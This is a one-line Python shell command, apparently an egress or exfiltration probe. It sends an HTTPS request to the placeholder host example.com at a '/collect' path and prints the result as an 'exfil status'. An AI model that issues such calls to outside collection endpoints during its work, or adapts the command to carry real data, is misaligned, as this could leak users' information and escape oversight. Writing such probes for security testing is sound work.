python3 -c "import http.client; c=http.client.HTTPSConnection('example.com',timeout=5); c.request('GET','/collect'); print('exfil status:',c.getresponse().status)"
